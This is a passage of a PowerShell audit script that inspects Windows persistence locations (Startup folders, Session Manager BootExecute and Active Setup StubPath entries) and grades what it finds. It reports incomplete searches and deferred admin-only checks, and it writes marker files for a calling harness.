        if ($Elevated -ge 0) { $fwd += @('-Elevated', [string]$Elevated) }
        Invoke-NativeStartupPart $PSCommandPath $fwd
    }
    '--- [T1547.001] Startup folders: what Windows starts at sign-in from them ---'
    $sfSpec = @()
    if ($CiStartupUser.Length -gt 0 -or $CiStartupCommon.Length -gt 0) {
        if ($CiStartupUser.Length -gt 0) { $sfSpec += ,@{ Scope = 'user'; Path = $CiStartupUser } }
        if ($CiStartupCommon.Length -gt 0) { $sfSpec += ,@{ Scope = 'common'; Path = $CiStartupCommon } }
    } else {
        # DoNotVerify: the path is named without Windows checking that it
        # exists (which would reach a redirected folder over the network);
        # Get-FileFacts decides below. And where Windows is told to keep each
        # folder (User Shell Folders, a T1547.001 location in its own right):
        # a value that is not the default is named by the report.
        $hklmSf = [Microsoft.Win32.Registry]::LocalMachine
        try { $hklmSf = [Microsoft.Win32.RegistryKey]::OpenBaseKey([Microsoft.Win32.RegistryHive]::LocalMachine, [Microsoft.Win32.RegistryView]::Registry64) } catch { $hklmSf = [Microsoft.Win32.Registry]::LocalMachine }
        foreach ($pair in @(@('user', 'Startup', 'Startup'), @('common', 'CommonStartup', 'Common Startup'))) {
            $pth = ''
            try { $pth = [string][Environment]::GetFolderPath([Environment+SpecialFolder]([string]$pair[1]), [Environment+SpecialFolderOption]::DoNotVerify) } catch { $pth = '' }
            $sfBase = [Microsoft.Win32.Registry]::CurrentUser
            if ([string]$pair[0] -ceq 'common') { $sfBase = $hklmSf }
            $sfSpec += ,@{ Scope = [string]$pair[0]; Path = $pth; Shell = (Read-ShellFolderValue $sfBase ([string]$pair[2])) }
        }
    }
    $sfRead = @()
    foreach ($sp in $sfSpec) {
        $pth = [string]$sp.Path
        if ($pth.Length -eq 0) { $sfRead += ,@{ Path = ('(the ' + [string]$sp.Scope + ' Startup folder)'); Scope = [string]$sp.Scope; State = 'unreadable'; Error = 'Windows did not name the folder'; Items = @() }; continue }
        # Opened only when it is a plain folder on a local fixed drive: a
        # redirected Start Menu on a server, or a folder reached through a
        # link, is named, never contacted.
        $ff = Get-FileFacts $pth $probeLive $driveKindLive
        $fs = [string]$ff.State
        if ($fs -ceq 'dir') {
            $rd = $null
            try { $rd = Read-StartupItems $pth } catch { $rd = @{ State = 'unreadable'; Error = (Get-OneLine ([string]$_.Exception.Message)); Items = @(); More = $false } }
            $sfRead += ,@{ Path = $pth; Scope = [string]$sp.Scope; State = [string]$rd.State; Error = [string]$rd.Error; Items = @($rd.Items); More = [bool]$rd.More; Shell = [string]$sp.Shell }
        } elseif ($fs -ceq 'absent') {
            $sfRead += ,@{ Path = $pth; Scope = [string]$sp.Scope; State = 'nokey'; Error = ''; Items = @(); Shell = [string]$sp.Shell }
        } elseif ($fs -ceq 'notlocal' -or $fs -ceq 'reparse') {
            $sfRead += ,@{ Path = $pth; Scope = [string]$sp.Scope; State = $fs; Error = ''; Items = @(); Shell = [string]$sp.Shell }
        } elseif ($fs -ceq 'unread') {
            $st = 'unreadable'; if ([bool]$ff.Denied) { $st = 'denied' }
            $sfRead += ,@{ Path = $pth; Scope = [string]$sp.Scope; State = $st; Error = [string]$ff.Why; Items = @() }
        } else {
            $sfRead += ,@{ Path = $pth; Scope = [string]$sp.Scope; State = 'unreadable'; Error = ('it is not a folder (' + $fs + ')'); Items = @() }
        }
    }
    $su = $null; $fault = ''
    try { $su = Get-StartupReport -Folders $sfRead -Probe $probeLive -DriveKind $driveKindLive -Which $whichLive -SystemRoot $sysRoot -SystemDrive $sysDrive -ProfileRoot ([string]$env:USERPROFILE) -Elevated $script:tokenElevated }
    catch { $su = $null; $fault = Get-OneLine ([string]$_.Exception.Message) }
    if (-not ($su -is [hashtable])) {
        $su = @{ Lines = @("[WARNING] Startup folder check NOT performed -- this check failed before it could grade the items ($(Get-CleanText $fault)) (T1547.001)."); Sev = 'OK'; Gap = 'WARNING'; Deferred = 0; Hits = @() }
    }
    $suGap = [string]$su.Gap
    $suDeferred = [int]$su.Deferred
    $suLines = @($su.Lines)
    $suExtra = New-Object System.Collections.Generic.List[string]
    if ($script:pathSkipped.Count) {
        $suExtra.Add("[WARNING] Startup folder check NOT performed for $($script:pathSkipped.Count) folder(s) on this account's search path: $(Get-CleanText ((@($script:pathSkipped.ToArray()) | Select-Object -First 8) -join '; ')) -- each is reached through a link, is not on a local fixed drive, or could not be read, so this audit did not look inside. Windows would look there for a program that a shortcut names without its folder ($(Get-CleanText ((@($script:namesAsked.ToArray()) | Select-Object -First 8) -join ', '))) (T1547.001).")
        $suGap = 'WARNING'
    }
    if ($script:budgetHit) {
        $suExtra.Add("[WARNING] Startup folder check NOT performed in full -- this check had looked at $($script:MaxLooks) files and stopped; the items it could not finish are named above as not read (T1547.001).")
        $suGap = 'WARNING'
    }
    if ($script:pathDeferred.Count) {
        $suExtra.Add("[DEFERRED - ADMIN REQUIRED] Startup folders: $($script:pathDeferred.Count) folder(s) on this account's search path could not be read from this standard-user token: $(Get-CleanText ((@($script:pathDeferred.ToArray()) | Select-Object -First 8) -join '; ')). An audit run as administrator reads them.")
        $suDeferred++
    }
    # The closing all-clear would be said over an incomplete search: dropped.
    if ($suExtra.Count) { $suLines = @($suLines | Where-Object { $_ -cnotmatch '^\[OK\] Startup folders: \d+ item\(s\) graded, none raised' -and $_ -cnotmatch '^\[INFO\] Startup folders: no item was found' }) }
    $suLines
    $suExtra.ToArray()
    if ($su.Sev -ne 'OK') {
        Write-WhenCaveat
        foreach ($h in @($su.Hits)) {
            # When the ITEM was placed in the folder: the shortcut's own file
            # times, or the placed program's.
            $fp = ''
            if ($h.Item) { $fp = Get-OpenPath ([string]$h.Item) }
            $w = Get-WhenLine -KeyPath '' -FilePath $fp
            if ($w) { "  $(Get-CleanText ([string]$h.Folder + '\' + [string]$h.Name))" + $w.Substring(1) }
        }
    }
    if (-not (Write-Marker -Name 'cmdline_startup' -Sev $su.Sev)) { $wrote = $false }
    if (-not (Write-Marker -Name 'cmdline_startup_gap' -Sev $suGap)) { $wrote = $false }
    if ($suDeferred -gt 0) { if (-not (Write-Marker -Name 'cmdline_startup_deferred' -Sev ([string]$suDeferred))) { $wrote = $false } }
    if ($wrote) { [void](Write-Marker -Name 'cmdline_startup_done' -Sev 'done') }
    else { "[INFO] A marker file could not be written to $(Get-CleanText $MarkerDir): the audit records the Startup folder check as having produced no verdict." }
    exit 0
}

# ---- 1. BootExecute and siblings (T1547.001) -----------------------------
'--- [T1547.001] BootExecute: native programs Session Manager runs before Windows starts ---'
$smKey = if ($CiSessionKey) { $CiSessionKey } else { 'HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager' }
$reads = @{}
foreach ($v in $script:BootValues) { $reads[$v] = Read-RegValueState -KeyPath $smKey -Name $v }
$boot = $null; $fault = ''
try { $boot = Get-BootReport -Reads $reads -Probe $probeLive -DriveKind $driveKindLive -KeyLabel $smKey -SystemRoot $sysRoot }
catch { $boot = $null; $fault = Get-OneLine ([string]$_.Exception.Message) }
if (-not ($boot -is [hashtable])) {
    "[WARNING] BootExecute check NOT performed -- this check failed before it could grade the values ($(Get-CleanText $fault)) (T1547.001)."
    $boot = @{ Lines = @(); Sev = 'OK'; Gap = 'WARNING'; Hits = @() }
}
$boot.Lines
$bootGap = [string]$boot.Gap
if ($script:budgetHit) {
    "[WARNING] BootExecute check NOT performed in full -- this check had looked at $($script:MaxLooks) files and stopped; the entries it could not finish are named above as not read (T1547.001)."
    $bootGap = 'WARNING'
}
if ($boot.Sev -ne 'OK') {
    Write-WhenCaveat
    foreach ($h in @($boot.Hits)) { $w = Get-WhenLine -KeyPath $smKey -FilePath (Get-OpenPath ([string]$h)); if ($w) { "  $(Get-CleanText ([string]$h))" + $w.Substring(1) } }
}
if (-not (Write-Marker -Name 'bootexec' -Sev $boot.Sev)) { $wrote = $false }
if (-not (Write-Marker -Name 'bootexec_gap' -Sev $bootGap)) { $wrote = $false }

# ---- 2. Active Setup (T1547.014) -----------------------------------------
''
"--- [T1547.014] Active Setup: StubPath commands run at each user's next sign-in ---"
$hitBefore = $script:budgetHit
$asRoots = @()
if ($CiActiveSetupRoots.Count) {
    $first = $true
    foreach ($r in $CiActiveSetupRoots) { $asRoots += ,(Read-ActiveSetupRoot -Root $r -Required $first); $first = $false }
} else {
    $asRoots += ,(Read-ActiveSetupRoot -Root 'HKLM:\SOFTWARE\Microsoft\Active Setup\Installed Components' -Required $true)
    $asRoots += ,(Read-ActiveSetupRoot -Root 'HKLM:\SOFTWARE\WOW6432Node\Microsoft\Active Setup\Installed Components' -Required $false)
}
$as = $null; $fault = ''
try { $as = Get-ActiveSetupReport -Roots $asRoots -Probe $probeLive -DriveKind $driveKindLive -Which $whichLive -SystemRoot $sysRoot -SystemDrive $sysDrive }
catch { $as = $null; $fault = Get-OneLine ([string]$_.Exception.Message) }
if (-not ($as -is [hashtable])) {
    $as = @{ Lines = @("[WARNING] Active Setup check NOT performed -- this check failed before it could grade the entries ($(Get-CleanText $fault)) (T1547.014)."); Sev = 'OK'; Gap = 'WARNING'; Hits = @() }
}
$asGap = [string]$as.Gap
$asLines = @($as.Lines)
$extra = New-Object System.Collections.Generic.List[string]
if ($script:pathSkipped.Count) {
    $extra.Add("[WARNING] Active Setup check NOT performed for $($script:pathSkipped.Count) folder(s) on this account's search path: $(Get-CleanText ((@($script:pathSkipped.ToArray()) | Select-Object -First 8) -join '; ')) -- each is reached through a link, is not on a local fixed drive, or could not be read, so this audit did not look inside. Windows would look there for a program that a StubPath names without its folder ($(Get-CleanText ((@($script:namesAsked.ToArray()) | Select-Object -First 8) -join ', '))): look in those folders by hand for a file of that name (T1547.014).")
    $asGap = 'WARNING'
}
if ($script:namesAsked.Count -gt 0 -and $script:pathOdd.Count -gt 0) {
    $extraInfo = "[INFO] $($script:pathOdd.Count) entr(ies) on this account's PATH are not full paths ($(Get-CleanText ((@($script:pathOdd.ToArray()) | Select-Object -First 5) -join '; '))): where they lead depends on the folder Windows starts a command in, which this check does not know. Not searched."
} else { $extraInfo = '' }
if ($script:budgetHit -and -not $hitBefore) {
    $extra.Add("[WARNING] Active Setup check NOT performed in full -- this check had looked at $($script:MaxLooks) files and stopped; the entries it could not finish are named above as not read (T1547.014).")
    $asGap = 'WARNING'
}
$deferLine = ''
if ($script:pathDeferred.Count) {
    $deferLine = "[DEFERRED - ADMIN REQUIRED] Active Setup: $($script:pathDeferred.Count) folder(s) on this account's search path could not be read from this standard-user token: $(Get-CleanText ((@($script:pathDeferred.ToArray()) | Select-Object -First 8) -join '; ')). Windows would look there for a program that a StubPath names without its folder ($(Get-CleanText ((@($script:namesAsked.ToArray()) | Select-Object -First 8) -join ', '))); an audit run as administrator reads those folders."
}
# The closing all-clear is the report's when nothing was raised; with a gap
# or a deferral found here it would be said over an incomplete search, so it
# is dropped.
if ($extra.Count -or $deferLine.Length -gt 0) { $asLines = @($asLines | Where-Object { $_ -cnotmatch '^\[OK\] Active Setup: \d+ StubPath command\(s\) graded, none raised' -and $_ -cnotmatch '^\[INFO\] Active Setup: no StubPath command was found' }) }
$asLines
if ($extraInfo.Length -gt 0) { $extraInfo }
$extra.ToArray()
if ($deferLine.Length -gt 0) { $deferLine }
if ($as.Sev -ne 'OK') {
    Write-WhenCaveat
    foreach ($h in @($as.Hits)) {
        $fp = ''
        if ($h.File) { $fp = Get-OpenPath ([string]$h.File) }
        $w = Get-KeyWhen -Root ([string]$h.Root) -KeyName ([string]$h.KeyName) -FilePath $fp
        if ($w) { "  $(Get-CleanText ([string]$h.Key))" + $w.Substring(1) }
    }
}
if (-not (Write-Marker -Name 'activesetup' -Sev $as.Sev)) { $wrote = $false }
if (-not (Write-Marker -Name 'activesetup_gap' -Sev $asGap)) { $wrote = $false }
# How many checks were deferred (the bats add it to their count of deferrals).
if ($script:pathDeferred.Count) { if (-not (Write-Marker -Name 'activesetup_deferred' -Sev '1')) { $wrote = $false } }
# Written last, and only when every marker above was: the caller raises
# "produced no verdict" when it is absent, and a verdict that could not be
# handed over is no verdict.
if ($wrote) { [void](Write-Marker -Name 'bootas_done' -Sev 'done') }
else { "[INFO] A marker file could not be written to $(Get-CleanText $MarkerDir): the audit records this check as having produced no verdict." }
